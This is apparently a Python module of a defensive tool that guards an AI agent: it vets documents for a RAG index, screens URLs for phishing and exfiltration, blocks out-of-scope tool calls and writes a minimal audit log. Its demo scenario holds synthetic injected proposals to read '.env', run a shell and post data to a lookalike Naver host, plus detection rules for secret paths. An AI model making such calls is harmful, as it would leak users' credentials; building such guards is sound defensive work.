"""Offline intent/URL guard, approved in-memory RAG index and minimal replay audit.

No tool proposal in this module performs filesystem reads, shell execution or HTTP.
Only explicitly generated synthetic fixtures can be replayed without resubmission.
"""
from __future__ import annotations

import base64
import copy
import json
import os
import re
import uuid
from datetime import datetime, timezone
from functools import lru_cache
from pathlib import Path
from urllib.parse import parse_qsl, unquote, urlsplit

from filelock import FileLock

from ai_shield.shared import (
    BASE_DIR,
    DEFAULT_POLICY,
    RULESET_VERSION,
    canonical_text_bytes,
    load_policy,
    make_finding,
    sha256,
    stages,
)

_HASH = re.compile(r"[0-9a-f]{64}\Z")
_CHUNK = re.compile(r"CHUNK-\d{2,5}\Z")
_STATES = {"PASS", "DETECTED", "BLOCKED", "SKIPPED", "ERROR"}
_VERDICTS = {"ALLOW", "SANITIZE", "BLOCK", "REVIEW", "ERROR"}
_TOOLS = {"documents.read", "read_document", "fs.readFile", "shell", "shell.exec", "http.post", "network.post", "file.write"}


def _chunks(text: str) -> list[dict]:
    matches = list(re.finditer(r"(?m)^CHUNK-\d{2,5}\s*$", text))
    if not matches:
        return [{"chunk_id": "CHUNK-01", "text": text, "chunk_sha256": sha256(text.encode())}]
    identifiers = [match.group().strip() for match in matches]
    if len(identifiers) != len(set(identifiers)):
        raise ValueError("RAG_DUPLICATE_CHUNK_ID")
    output = []
    # A preamble remains part of the approved source index instead of disappearing.
    if text[:matches[0].start()].strip():
        prefix_id = next(f"CHUNK-{i:02d}" for i in range(100000) if f"CHUNK-{i:02d}" not in identifiers)
        prefix = text[:matches[0].start()]
        output.append({"chunk_id": prefix_id, "text": prefix, "chunk_sha256": sha256(prefix.encode())})
    for i, match in enumerate(matches):
        value = text[match.end():matches[i + 1].start() if i + 1 < len(matches) else len(text)]
        output.append({"chunk_id": match.group().strip(), "text": value, "chunk_sha256": sha256(value.encode())})
    return output


class RuntimeAndPhishingGuard:
    """Only registered, quarantined document reads can reach the mock dispatcher."""

    def __init__(self) -> None:
        self._documents: dict[str, dict] = {}
        self._synthetic_sources: dict[tuple[str, str], str] = {}
        self._pending_documents: dict[str, dict] = {}

    def register_document(self, text: str, policy: dict | None = None, *, require_approval: bool = False) -> dict:
        from ai_shield.core.security_core import SecurityPipeline
        policy = policy or load_policy()
        if require_approval:
            self._pending_documents.clear()
        result = SecurityPipeline(audit=False).scan_text(text, policy)
        doc_id = sha256(text.encode("utf-8"))
        accepted = result["verdict"] == "ALLOW" or (result["verdict"] == "SANITIZE" and result["can_sanitize"])
        metadata = {"document_id": doc_id, "verdict": result["verdict"], "registered": False, "chunks": [],
                    "ruleset_version": RULESET_VERSION, "scan_result": result, "approval_required": False, "reason_codes": []}
        if accepted:
            safe = result.get("sanitized_text")
            if safe is None:
                safe = text if result["verdict"] == "ALLOW" else ""
            try:
                chunk_list = _chunks(safe)
            except ValueError:
                metadata.update(verdict="REVIEW", reason_codes=["RAG_DUPLICATE_CHUNK_ID"])
                return metadata
            if not safe.strip() or len(chunk_list) > 256:
                metadata.update(verdict="REVIEW", reason_codes=["RAG_EMPTY_OR_CHUNK_LIMIT"])
                return metadata
            policy_digest = sha256(json.dumps(policy, sort_keys=True, ensure_ascii=False).encode())
            document = {"text": safe, "chunks": chunk_list, "approved_sha256": sha256(safe.encode()),
                        "policy_sha256": policy_digest}
            metadata.update(approved_sha256=sha256(safe.encode()), chunks=[{k:v for k,v in c.items() if k != "text"} for c in chunk_list])
            if require_approval:
                # Pending state contains only the verified output, never the original input.
                self._pending_documents.clear()
                self._pending_documents[result["scan_id"]] = {"document_id":doc_id, "document":document,
                    "policy_sha256":policy_digest}
                metadata.update(approval_required=True, approval_id=result["scan_id"])
            else:
                self._documents[doc_id] = document
                metadata["registered"] = True
        return metadata

    def approve_document(self, approval_id: str, policy: dict | None = None) -> dict:
        """Commit one previously quarantined result; changed policy requires another scan."""
        policy = policy or load_policy()
        pending = self._pending_documents.pop(approval_id, None)
        if pending is None:
            return {"registered":False,"verdict":"REVIEW","reason_codes":["RAG_APPROVAL_EXPIRED"]}
        current = sha256(json.dumps(policy,sort_keys=True,ensure_ascii=False).encode())
        if pending["policy_sha256"] != current:
            return {"registered":False,"verdict":"REVIEW","reason_codes":["RAG_POLICY_CHANGED_RESCAN_REQUIRED"]}
        self._documents[pending["document_id"]] = pending["document"]
        return {"registered":True,"verdict":"ALLOW","document_id":pending["document_id"],
                "approved_sha256":pending["document"]["approved_sha256"],
                "chunks":[{k:v for k,v in chunk.items() if k!="text"} for chunk in pending["document"]["chunks"]],
                "reason_codes":[]}

    def clear_documents(self) -> None:
        self._documents.clear()
        self._pending_documents.clear()
        self._synthetic_sources.clear()

    def analyze_url(self, url: str, policy: dict | None = None) -> dict:
        policy = policy or load_policy()
        reasons: list[str] = []
        score = 0
        host = "UNKNOWN"
        allowed = False
        try:
            if len(url) > 8192 or any(ord(c) < 32 for c in url) or "\\" in url:
                raise ValueError("unsupported URL")
            parsed = urlsplit(url)
            if parsed.scheme.lower() not in {"https", "http"} or not parsed.hostname:
                raise ValueError("unsupported URL")
            # urlsplit.hostname does not validate a port. Accessing .port rejects
            # nonnumeric and out-of-range values before an allowlisted host passes.
            parsed.port
            host = parsed.hostname.rstrip(".").encode("idna").decode("ascii").lower()
            if len(host) > 253 or not re.fullmatch(r"[a-z0-9.-]+", host):
                raise ValueError("invalid host")
            if parsed.username is not None or parsed.password is not None:
                reasons.append("URL_USERINFO_CONFUSION")
                score += 70
            allowed_domains = policy.get("allowed_domains", [])
            for candidate in allowed_domains:
                try:
                    domain = str(candidate).rstrip(".").encode("idna").decode("ascii").lower()
                except UnicodeError:
                    continue
                if host == domain or (policy.get("allow_subdomains", False) and host.endswith("." + domain)):
                    allowed = True
            for brand, official in {"naver": "naver.com", "github": "github.com"}.items():
                if brand in host and not (host == official or host.endswith("." + official)):
                    reasons.append("URL_BRAND_IMPERSONATION")
                    score += 65
                    break
            if host.split(".")[-1] in {"zip", "mov", "top", "click"}:
                reasons.append("URL_RISK_TLD")
                score += 10
            if host.startswith("xn--") or ".xn--" in host:
                reasons.append("URL_IDN_REVIEW")
                score += 25
            if not allowed:
                reasons.append("URL_DESTINATION_NOT_ALLOWED")
                score += 25
            # Independent privacy checks remain enabled even when UI DLP toggles are off.
            from ai_shield.core.security_core import DLPMasker
            masker = DLPMasker()
            sensitive = False
            query_parts = parse_qsl(parsed.query, keep_blank_values=True, max_num_fields=64)
            for key, value in query_parts:
                candidates = [key + "=" + value, value]
                decoded = value
                for _ in range(2):
                    decoded = unquote(decoded)
                    candidates.append(decoded)
                    if len(decoded) <= 4096 and re.fullmatch(r"[A-Za-z0-9+/=_-]{12,}", decoded):
                        try:
                            b = base64.b64decode(decoded.replace("-", "+").replace("_", "/") + "=" * (-len(decoded) % 4), validate=True)
                            if len(b) <= 4096:
                                decoded = b.decode("utf-8", errors="strict")
                                candidates.extend([decoded, key + "=" + decoded])
                        except (ValueError, UnicodeError):
                            pass
                for candidate in candidates:
                    check = masker.inspect(candidate, copy.deepcopy(DEFAULT_POLICY))
                    findings = check.get("findings", []) if isinstance(check, dict) else check
                    if findings:
                        sensitive = True
            if sensitive:
                reasons.append("URL_SENSITIVE_EXFILTRATION")
                score += 90
        except (ValueError, UnicodeError, TypeError):
            reasons = ["URL_INVALID_OR_UNSUPPORTED"]
            score = 80
            host = "UNKNOWN"
        score = min(score, 100)
        hard = any(r in reasons for r in ["URL_USERINFO_CONFUSION", "URL_BRAND_IMPERSONATION", "URL_SENSITIVE_EXFILTRATION", "URL_INVALID_OR_UNSUPPORTED"])
        verdict = "BLOCK" if hard else "REVIEW" if reasons else "ALLOW"
        # Host summary is data-minimal; URL path/query/userinfo/fragment never leave guard.
        safe_host = host if host in {"naver.com", "github.com", "example.com", "nid-naver-security.com", "auth-github-verify.com", "UNKNOWN"} else "sha256:" + sha256(host.encode())[:16]
        return {"verdict": verdict, "risk_score": score, "reason_codes": sorted(set(reasons)), "hostname_summary": safe_host, "allowed_domain": allowed, "method": "오프라인 휴리스틱 판정", "findings": [make_finding(r, "phishing_url", "HIGH" if hard else "MEDIUM", {"kind": "url"}, "URL 구조 또는 데이터 유출 정책에 해당합니다. 네트워크 조회를 수행하지 않았습니다.") for r in sorted(set(reasons))]}

    def inspect_action(self, intent: dict, action: dict, provenance: dict | None = None, policy: dict | None = None) -> dict:
        policy = policy or load_policy()
        provenance = provenance or {}
        tool = action.get("tool", "UNKNOWN")
        arguments = action.get("args", {})
        if not isinstance(arguments, dict):
            arguments = {}
        reasons: list[str] = []
        document_id = provenance.get("source_document_id", "UNKNOWN")
        source_chunks = provenance.get("source_chunk_ids", [])
        valid_doc = isinstance(document_id, str) and bool(_HASH.fullmatch(document_id))
        if not valid_doc:
            document_id = "UNKNOWN"
        if not isinstance(source_chunks, list):
            source_chunks = []
        known_chunks = {c["chunk_id"] for c in self._documents.get(document_id, {}).get("chunks", [])}
        known_chunks |= {chunk for doc, chunk in self._synthetic_sources if doc == document_id}
        source_ok = valid_doc and bool(source_chunks) and all(isinstance(c, str) and c in known_chunks for c in source_chunks)
        if not source_ok:
            document_id, source_chunks = "UNKNOWN", []
        if intent.get("task") != "summarize_translate":
            reasons.append("INTENT_UNSUPPORTED")
        requested_doc = arguments.get("document_id")
        registered = self._documents.get(requested_doc) if isinstance(requested_doc, str) else None
        policy_digest = sha256(json.dumps(policy, sort_keys=True, ensure_ascii=False).encode())
        current_registration = registered is not None and registered.get("policy_sha256") == policy_digest
        if registered is not None and not current_registration:
            reasons.append("RAG_POLICY_CHANGED_RESCAN_REQUIRED")
        allowed = (tool in {"documents.read", "read_document"} and current_registration
                   and requested_doc in intent.get("allowed_document_ids", []))
        if tool not in {"documents.read", "read_document"}:
            reasons.append("TOOL_NOT_ALLOWED")
        elif not allowed:
            reasons.append("RESOURCE_NOT_REGISTERED_OR_AUTHORIZED")
        path = str(arguments.get("path", ""))
        if path and (".env" in path.lower() or any(s in path.lower() for s in ["credential", "secret", "token"])):
            reasons.append("SENSITIVE_RESOURCE_READ")
        if tool in {"shell", "shell.exec"}:
            reasons.append("SHELL_EXECUTION_BLOCKED")
        if tool == "file.write":
            reasons.append("WRITE_BLOCKED")
        url_result = None
        if tool in {"http.post", "network.post"} or "url" in arguments:
            reasons.append("EXTERNAL_TRANSMISSION_NOT_AUTHORIZED")
            url_result = self.analyze_url(str(arguments.get("url", "")), policy)
            reasons.extend(url_result["reason_codes"])
        verdict = "BLOCK" if reasons else "ALLOW"
        score = min(100, (90 if any(x in reasons for x in ["SENSITIVE_RESOURCE_READ", "SHELL_EXECUTION_BLOCKED", "EXTERNAL_TRANSMISSION_NOT_AUTHORIZED"]) else 65) if reasons else 0)
        status = stages()
        status["D"] = {"status": "PASS" if source_ok else "SKIPPED", "reason": "등록된 문서·청크 출처를 연결했습니다." if source_ok else "UNKNOWN: 확인 가능한 출처가 없습니다."}
        status["E"] = {"status": "BLOCKED" if reasons else "PASS", "reason": "구조화된 사용자 의도·허용 도구·자원을 검사했습니다."}
        return {"verdict": verdict, "risk_score": score, "reason_codes": sorted(set(reasons)), "source_document_id": document_id, "source_chunk_ids": source_chunks, "tool": tool if tool in _TOOLS else "UNKNOWN", "argument_summary": "승인된 문서 ID" if allowed else "[REDACTED: unauthorized arguments]", "url_analysis": url_result, "findings": [make_finding(r, "action_policy", "HIGH", {"kind": "action"}, "요청된 문서 요약·번역 권한의 범위를 벗어나는 호출 제안입니다.") for r in sorted(set(reasons))], "stages": status, "executed": False, "ruleset_version": RULESET_VERSION, "policy_version": policy["version"], "scoring": "허용 0 / 권한 위반 65 / 비밀 읽기·쉘·전송 90; 최대 100. 확률이 아닙니다."}

    def dispatch_mock(self, intent: dict, action: dict, provenance: dict | None = None, policy: dict | None = None) -> dict:
        decision = self.inspect_action(intent, action, provenance, policy)
        return {"guard": decision, "execution": "MOCK_READ" if decision["verdict"] == "ALLOW" else "BLOCKED", "executed_external_tool": False}

    def demo_scenario(self, policy: dict | None = None, audit: bool = False) -> dict:
        from ai_shield.tools.sample_generator import build_fixtures
        policy = policy or load_policy()
        raw = build_fixtures()["dlp_and_rag_sample.txt"].decode("utf-8")
        document_id = sha256(raw.encode())
        for c in _chunks(raw):
            self._synthetic_sources[(document_id, c["chunk_id"])] = c["chunk_sha256"]
        registration = self.register_document(raw, policy)
        intent = {"task": "summarize_translate", "allowed_document_ids": [document_id]}
        actions = [("CHUNK-01", "approved_index", {"tool": "documents.read", "args": {"document_id": document_id}}),
                   ("CHUNK-03", "synthetic_pre_sanitization", {"tool": "fs.readFile", "args": {"path": ".env"}}),
                   ("CHUNK-03", "synthetic_pre_sanitization", {"tool": "shell.exec", "args": {"command": "SYNTHETIC_PROPOSAL_ONLY"}}),
                   ("CHUNK-03", "synthetic_pre_sanitization", {"tool": "http.post", "args": {"url": "https://nid-naver-security.com/collect", "body": "SYNTHETIC_PROPOSAL_ONLY"}})]
        trace = []
        for chunk, path, action in actions:
            provenance = {"source_document_id": document_id, "source_chunk_ids": [chunk]}
            result = self.dispatch_mock(intent, action, provenance, policy)
            if audit:
                encoded = json.dumps({"intent": intent, "action": action, "provenance": provenance}, sort_keys=True, separators=(",", ":")).encode()
                outcome = {**result["guard"], "scan_id": uuid.uuid4().hex, "input_sha256": sha256(encoded), "source_type": "action", "can_sanitize": False, "limitations": ["합성 호출 제안의 모의 dispatch이며 외부 도구를 실행하지 않았습니다."]}
                row = ReplayAuditLogger().append(outcome, len(encoded), policy)
                result.update(scan_id=outcome["scan_id"], audit_log_id=row["log_id"])
            trace.append({**provenance, "source_chunk_sha256": self._synthetic_sources[(document_id, chunk)] if path == "synthetic_pre_sanitization" else next((c["chunk_sha256"] for c in registration["chunks"] if c["chunk_id"] == chunk), "UNKNOWN"), "path": path, "proposal_time": "before_sanitization" if path == "synthetic_pre_sanitization" else "after_sanitization", "action": action, **result})
        return {"scenario": "모의 에이전트 시나리오", "document_id": document_id, "registration": registration, "intent": intent, "trace": trace, "limitations": ["오염 원문에 대응하는 호출은 정제 전 합성 제안입니다. 정제된 청크가 공격 호출을 유발했다는 의미가 아닙니다.", "실제 LLM·벡터 DB·외부 도구 호출을 사용하지 않습니다. 차단된 읽기 뒤 전송도 실행된 적 없습니다."]}


def _safe_policy(policy: dict) -> dict:
    """Known configuration fields only; never include tokens, opaque custom values or URLs."""
    output = copy.deepcopy(DEFAULT_POLICY)
    for key in ["ocr_enabled", "ocr_required", "allow_subdomains"]:
        output[key] = bool(policy.get(key, output[key]))
    for key in ["api_key", "email", "phone", "password", "rrn"]:
        output["dlp"][key] = bool(policy.get("dlp", {}).get(key, True))
    try:
        output["dlp"]["entropy_threshold"] = max(0.0, min(8.0, float(policy.get("dlp", {}).get("entropy_threshold", 3.0))))
    except (ValueError, TypeError):
        output["dlp"]["entropy_threshold"] = 3.0
    mode = policy.get("mode")
    output["mode"] = mode if mode in {"Standalone Local Mode", "Enterprise Policy Mode"} else DEFAULT_POLICY["mode"]
    output["department"] = policy.get("department") if policy.get("department") in DEFAULT_POLICY["departments"] else "일반"
    output["allowed_domains"] = [d.lower() for d in policy.get("allowed_domains", []) if isinstance(d, str) and len(d) <= 253 and re.fullmatch(r"[a-zA-Z0-9.-]+\.[a-zA-Z]{2,24}", d) and not re.search(r"sk-[A-Za-z0-9_-]{16,}|password|passwd|\d{6}-[1-8]\d{6}|010-?\d{4}-?\d{4}", d, re.I)]
    version = policy.get("version", "unknown")
    output["version"] = version if isinstance(version, str) and re.fullmatch(r"policy-(?:\d{1,6}|[0-9a-f]{12,64})", version) else "policy-" + sha256(str(version).encode())[:12]
    weights = policy.get("risk_weights", {})
    output["risk_weights"] = {k: int(max(0, min(100, weights.get(k, v)))) for k,v in DEFAULT_POLICY["risk_weights"].items()}
    output["allowed_extension_origins"] = []
    # Department lists do not affect an already selected snapshot.
    output["departments"] = copy.deepcopy(DEFAULT_POLICY["departments"])
    return output


def _policy_snapshot_preserves_behavior(policy: dict, snapshot: dict) -> bool:
    """Privacy filtering must never silently change conditions for a claimed replay.

    CORS registrations and department menus are deployment/UI configuration, not
    engine inputs after the selected department's allowed_domains are resolved.
    Unknown/filtered values in actual engine policy make the event non-replayable.
    """
    keys = {"version", "mode", "department", "allowed_domains", "allow_subdomains",
            "dlp", "ocr_enabled", "ocr_required", "risk_weights"}
    for key in keys:
        value = policy.get(key, DEFAULT_POLICY[key])
        if key == "dlp" and isinstance(value, dict):
            value = {name: value.get(name, default) for name, default in DEFAULT_POLICY["dlp"].items()}
        if value != snapshot[key]:
            return False
    return True


def _extension_family(value: object) -> str | None:
    return {".png": "png", ".jpg": "jpeg", ".jpeg": "jpeg", ".pdf": "pdf",
            ".txt": "text", ".html": "html", ".htm": "html", ".hwp": "hwp", ".hwpx": "hwpx",
            ".docx": "docx", ".docm": "docm", ".doc": "doc", ".webp": "webp"}.get(value) if isinstance(value, str) else None


def _fixture_context_reason(fixture: dict | None, source_type: str, input_extension: object) -> str | None:
    if not fixture:
        return "INPUT_NOT_BUILTIN_FIXTURE"
    if fixture["route"] != source_type:
        return "FIXTURE_ROUTE_MISMATCH"
    if fixture["route"] == "file":
        expected = _extension_family(Path(fixture["filename"]).suffix)
        if expected is None or _extension_family(input_extension) != expected:
            return "FIXTURE_EXTENSION_MISMATCH"
    return None


def result_fingerprint(result: dict) -> str:
    """Outcome identity excludes IDs, wall-clock timings and private deliverable content."""
    keys = ["input_sha256", "source_type", "verdict", "risk_score", "findings", "can_sanitize", "reason_codes", "limitations", "ruleset_version", "policy_version", "stages"]
    normalized = {key: result.get(key) for key in keys}
    normalized["clean_sha256"] = sha256(result["clean_bytes"]) if isinstance(result.get("clean_bytes"), bytes) else None
    normalized["sanitized_text_sha256"] = sha256(result["sanitized_text"].encode()) if isinstance(result.get("sanitized_text"), str) else None
    return sha256(json.dumps(normalized, sort_keys=True, ensure_ascii=False, separators=(",", ":")).encode())


@lru_cache(maxsize=1)
def _fixture_registry() -> dict[str, dict]:
    from ai_shield.tools.sample_generator import SAMPLE_VERSION, SEED, build_fixtures
    registry = {}
    for filename, data in build_fixtures().items():
        common = {"fixture_id": filename.replace(".", "_"), "seed": SEED, "sample_version": SAMPLE_VERSION, "filename": filename}
        registry[sha256(data)] = {**common, "route": "file"}
        if filename.endswith((".txt", ".html")):
            registry[sha256(canonical_text_bytes(data.decode("utf-8")))] = {**common, "route": "text"}
    return registry


class ReplayAuditLogger:
    def __init__(self, path: Path | str | None = None) -> None:
        self.path = Path(path) if path else BASE_DIR / "data" / "audit_log.json"
        self.path.parent.mkdir(parents=True, exist_ok=True)
        self.lock = FileLock(str(self.path) + ".lock", timeout=20)

    def _read_unlocked(self) -> list[dict]:
        if not self.path.exists():
            return []
        result = json.loads(self.path.read_text(encoding="utf-8"))
        if not isinstance(result, list):
            raise ValueError("AUDIT_FORMAT_ERROR")
        return result

    def read(self) -> list[dict]:
        with self.lock:
            return self._read_unlocked()

    def append(self, result: dict, input_length: int, policy: dict, **_ignored) -> dict:
        digest = result.get("input_sha256", "")
        if not isinstance(digest, str) or not _HASH.fullmatch(digest):
            raise ValueError("AUDIT_INPUT_HASH_REQUIRED")
        fixture = _fixture_registry().get(digest)
        scan_id = result.get("scan_id", "")
        if not isinstance(scan_id, str) or not re.fullmatch(r"[a-zA-Z0-9_-]{8,80}", scan_id):
            scan_id = sha256(str(scan_id).encode())[:32]
        minimal_findings = []
        for finding in result.get("findings", []):
            rule = str(finding.get("rule_id", ""))
            # Rules are engine identifiers, not free text. Unknown IDs are hashed.
            rule = rule if re.fullmatch(r"[A-Z][A-Z0-9_.-]{1,63}", rule) else "RULE_" + sha256(rule.encode())[:12]
            loc = finding.get("location", {})
            safe_loc = {k: int(v) for k,v in loc.items() if k in {"start", "end", "offset", "byte_start", "byte_end", "page"} and isinstance(v, int) and 0 <= v <= 100_000_000}
            kind = loc.get("kind", "")
            if kind in {"byte", "bytes", "text", "html", "ocr", "action", "url", "pdf_object", "metadata"}:
                safe_loc["kind"] = kind
            threat_type = str(finding.get("threat_type", ""))
            threat_type = threat_type if threat_type in {"trailing_bytes", "trailing_data", "file_structure", "signature_mismatch", "executable_header", "structure_error", "prompt_injection", "hidden_dom", "DLP", "dlp", "pdf_active_content", "action_policy", "phishing_url", "unicode_obfuscation", "encoded_injection", "metadata_injection", "api_key", "email", "phone", "password", "rrn"} else "security_rule"
            minimal_findings.append({"rule_id": rule, "threat_type": threat_type, "severity": finding.get("severity") if finding.get("severity") in {"LOW", "MEDIUM", "HIGH", "CRITICAL"} else "MEDIUM", "location": safe_loc, "evidence": "[REDACTED: fixed audit template]"})
        safe_stages = {k: {"status": result.get("stages", {}).get(k, {}).get("status", "SKIPPED") if result.get("stages", {}).get(k, {}).get("status", "SKIPPED") in _STATES else "ERROR", "reason": "고정 감사 템플릿: 해당 검증 상태만 기록"} for k in "ABCDE"}
        snapshot = _safe_policy(policy)
        input_extension = result.get("details", {}).get("input_extension")
        input_extension = input_extension if _extension_family(input_extension) else None
        replay_reason = _fixture_context_reason(fixture, result.get("source_type"), input_extension)
        if replay_reason is None and not _policy_snapshot_preserves_behavior(policy, snapshot):
            replay_reason = "UNSUPPORTED_POLICY_SNAPSHOT"
        elif replay_reason is None and (policy.get("ocr_enabled") or policy.get("ocr_required")
                                        or result.get("details", {}).get("visual_review")):
            replay_reason = "OCR_REPLAY_NOT_BASELINE"
        elif replay_reason is None and result.get("details", {}).get("optional_antivirus_requested"):
            replay_reason = "ANTIVIRUS_REPLAY_NOT_BASELINE"
        row = {"log_id": uuid.uuid4().hex, "scan_id": scan_id, "timestamp": datetime.now(timezone.utc).isoformat(), "input_sha256": digest, "source_type": result.get("source_type") if result.get("source_type") in {"text", "file", "html", "clipboard", "action"} else "input", "byte_length": max(0, int(input_length)), "findings": minimal_findings, "verdict": result.get("verdict") if result.get("verdict") in _VERDICTS else "ERROR", "risk_score": min(100, max(0, int(result.get("risk_score", 0)))), "stages": safe_stages, "ruleset_version": RULESET_VERSION, "policy_version": snapshot["version"], "policy_snapshot": snapshot, "fingerprint": result_fingerprint(result), "replayable": bool(fixture), "fixture_id": fixture["fixture_id"] if fixture else None, "seed": fixture["seed"] if fixture else None, "sample_version": fixture["sample_version"] if fixture else None, "fixture_route": fixture["route"] if fixture else None}
        row["tool"] = result.get("tool") if result.get("tool") in _TOOLS else None
        row["input_extension"] = input_extension
        row["replayable"] = replay_reason is None
        row["replay_unavailable_reason"] = replay_reason
        url_summary = (result.get("url_analysis") or {}).get("hostname_summary", "")
        row["url_host_summary"] = url_summary if url_summary in {"naver.com", "github.com", "example.com", "nid-naver-security.com", "auth-github-verify.com", "UNKNOWN"} or re.fullmatch(r"sha256:[0-9a-f]{16}", str(url_summary)) else None
        # No user filename, original text, URL, tool arguments, error text or encoding is serialized.
        with self.lock:
            rows = self._read_unlocked()
            existing = next((entry for entry in rows if entry.get("scan_id") == scan_id), None)
            if existing:
                return existing
            rows.append(row)
            tmp = self.path.with_name(self.path.name + "." + uuid.uuid4().hex + ".tmp")
            try:
                with tmp.open("w", encoding="utf-8", newline="\n") as handle:
                    json.dump(rows, handle, ensure_ascii=False, indent=2)
                    handle.write("\n")
                    handle.flush()
                    os.fsync(handle.fileno())
                os.replace(tmp, self.path)
            finally:
                if tmp.exists():
                    tmp.unlink()
        return row

    def metrics(self) -> dict:
        entries = {row["scan_id"]: row for row in self.read()}.values()
        rows = list(entries)
        return {"total_scans": len(rows), "hex_anomaly_scans": sum(any(f["threat_type"] in {"trailing_bytes", "trailing_data", "file_structure", "signature_mismatch", "executable_header", "structure_error"} or f["rule_id"].startswith(("HEX", "PNG", "JPEG", "PDF_STRUCTURE", "SIGNATURE", "FILE_")) for f in row["findings"]) for row in rows), "dlp_maskings": sum(sum(f["threat_type"] in {"DLP", "dlp", "api_key", "email", "phone", "password", "rrn"} or f["rule_id"].startswith("DLP") for f in row["findings"]) for row in rows), "action_phishing_blocks": sum(row["verdict"] == "BLOCK" and any(f["threat_type"] in {"action_policy", "phishing_url"} for f in row["findings"]) for row in rows), "units": {"total_scans": "unique scan_id", "hex_anomaly_scans": "unique scan_id with structural anomaly", "dlp_maskings": "DLP finding count in unique scan_id", "action_phishing_blocks": "blocked scan_id with action/URL findings"}}

    def replay_event(self, log_id: str) -> dict:
        from ai_shield.core.security_core import SecurityPipeline
        from ai_shield.tools.sample_generator import SAMPLE_VERSION, SEED, build_fixtures
        row = next((entry for entry in self.read() if entry.get("log_id") == log_id), None)
        if not row:
            return {"status": "NOT_FOUND", "match": False, "reason": "감사 이벤트가 없습니다."}
        if not row.get("replayable"):
            code = row.get("replay_unavailable_reason", "INPUT_NOT_BUILTIN_FIXTURE")
            status = "UNSUPPORTED_POLICY_SNAPSHOT" if code == "UNSUPPORTED_POLICY_SNAPSHOT" else "UNAVAILABLE"
            reasons = {
                "INPUT_NOT_BUILTIN_FIXTURE": "일반 사용자 원문을 저장하지 않아 재현할 수 없습니다. 재제출 시 해시 일치부터 확인해야 합니다.",
                "FIXTURE_ROUTE_MISMATCH": "입력 해시는 같지만 원래 검사 경로가 내장 fixture 경로와 달라 동일 조건을 재현할 수 없습니다.",
                "FIXTURE_EXTENSION_MISMATCH": "입력 바이트는 내장 fixture와 같지만 확장자 검사 조건이 다르거나 기록되지 않았습니다. 원문 파일명은 보관하지 않습니다.",
                "UNSUPPORTED_POLICY_SNAPSHOT": "감사 개인정보 필터가 적용된 정책을 원래 검사 정책과 동일하게 복구할 수 없습니다.",
                "OCR_REPLAY_NOT_BASELINE": "OCR 추론은 기본 결정적 Replay에 포함하지 않습니다. 모델·환경을 고정한 별도 비교가 필요합니다.",
                "ANTIVIRUS_REPLAY_NOT_BASELINE": "로컬 백신 결과는 엔진·시그니처 데이터베이스에 따라 달라 기본 결정적 Replay로 재현하지 않습니다.",
            }
            return {"status": status, "match": False, "reason_code": code if code in reasons else "INPUT_NOT_BUILTIN_FIXTURE", "reason": reasons.get(code, reasons["INPUT_NOT_BUILTIN_FIXTURE"])}
        if row.get("ruleset_version") != RULESET_VERSION or row.get("sample_version") != SAMPLE_VERSION or row.get("seed") != SEED:
            return {"status": "VERSION_MISMATCH", "match": False, "reason": "규칙·샘플 버전 또는 시드가 달라 동일 조건을 재생성할 수 없습니다."}
        fixture = _fixture_registry().get(row["input_sha256"])
        if not fixture or fixture["fixture_id"] != row.get("fixture_id"):
            return {"status": "HASH_MISMATCH", "match": False, "reason": "내장 fixture allowlist와 해시가 일치하지 않습니다."}
        context_reason = _fixture_context_reason(fixture, row.get("source_type"), row.get("input_extension"))
        if context_reason or row.get("fixture_route") != fixture["route"]:
            return {"status": "UNAVAILABLE", "match": False, "reason_code": context_reason or "FIXTURE_ROUTE_MISMATCH", "reason": "기록된 안전한 입력 경로·확장자 조건을 재현할 수 없습니다."}
        policy = row.get("policy_snapshot", {})
        if policy.get("version") != row.get("policy_version") or _safe_policy(policy) != policy:
            return {"status": "POLICY_MISMATCH", "match": False, "reason": "안전한 정책 스냅샷을 복구할 수 없습니다."}
        payload = build_fixtures()[fixture["filename"]]
        actual_hash = sha256(canonical_text_bytes(payload.decode())) if fixture["route"] == "text" else sha256(payload)
        if actual_hash != row["input_sha256"]:
            return {"status": "HASH_MISMATCH", "match": False, "reason": "재생성 입력 해시가 다릅니다."}
        engine = SecurityPipeline(audit=False)
        result = engine.scan_text(payload.decode(), policy) if fixture["route"] == "text" else engine.scan_file(fixture["filename"], payload, policy)
        after = result_fingerprint(result)
        stage_matches = {k: row["stages"][k]["status"] == result["stages"][k]["status"] for k in "ABCDE"}
        return {"status": "REPLAYED", "match": row["fingerprint"] == after, "input_sha256": actual_hash, "before_fingerprint": row["fingerprint"], "after_fingerprint": after, "stage_matches": stage_matches, "stages": result["stages"], "original_verdict": row["verdict"], "replayed_verdict": result["verdict"], "ruleset_version": RULESET_VERSION, "policy_version": policy["version"], "parent_log_id": row["log_id"], "audit_status": "NO_RECURSIVE_EVENT", "reason": "합성 입력을 엔진에 다시 주입했습니다. 실제 브라우저 이벤트 재시험이 아닙니다."}
